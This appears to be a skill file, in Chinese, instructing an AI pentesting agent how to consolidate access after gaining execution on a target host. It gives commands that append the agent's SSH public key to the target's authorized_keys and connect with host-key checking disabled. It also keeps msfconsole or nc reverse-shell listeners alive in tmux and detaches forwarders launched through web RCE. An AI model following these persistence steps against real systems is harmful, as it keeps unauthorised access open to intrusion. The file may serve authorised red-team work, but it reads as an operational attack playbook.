---
name: channel-consolidation
description: "通道巩固：SSH 切换与 tmux 持久会话"
---

# 执行通道巩固与低延迟交互

- **优先切 SSH 非交互**：拿到首条执行权且目标通 22 端口，立即追加公钥切 `ssh -i` 直连（高并发、有退出码），禁通过高延迟利用脚本轮询。
- **无 SSH 或需长驻交互时用 `tmux` 托管**：Docker/Windows/交互式 `msfconsole` 或回连壳，用 `aegis-<TASK>` 命名会话托管在后台，交接时在 `aegis_stop_task` 写明会话名，切回 SSH 或事毕后立即 `kill-session` 清场。
- **后台进程必脱离管道**：Web RCE/`popen` 起转发器禁直接 `cmd &`，改用 `setsid <cmd> </dev/null >/tmp/bg.log 2>&1 &`。

```bash
# 1) 目标开 22 端口：追加 SSH 公钥并验证直连
[ -f ~/.ssh/id_ed25519 ] || ssh-keygen -t ed25519 -N "" -f ~/.ssh/id_ed25519
PUBKEY=$(cat ~/.ssh/id_ed25519.pub)
# 通过现有通道追加（禁 > 覆盖）：mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo "$PUBKEY" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 -i ~/.ssh/id_ed25519 <USER>@<HOST> "id"

# 2) 无 SSH / 交互会话兜底：tmux 命名会话托管
tmux new-session -d -s "aegis-<TASK>" "<CMD>"          # 如 msfconsole -q 或 nc -lvnp <PORT>
tmux send-keys -t "aegis-<TASK>" "<COMMAND>" C-m       # 向持久会话发指令
sleep 2 && tmux capture-pane -t "aegis-<TASK>" -p -S -80
tmux kill-session -t "aegis-<TASK>"                    # 废弃或事毕清场
```
- **判据**：`ssh -i` 秒级返回 `uid=`，或 `tmux capture-pane` 拿到预期回显且交接/清理明确。

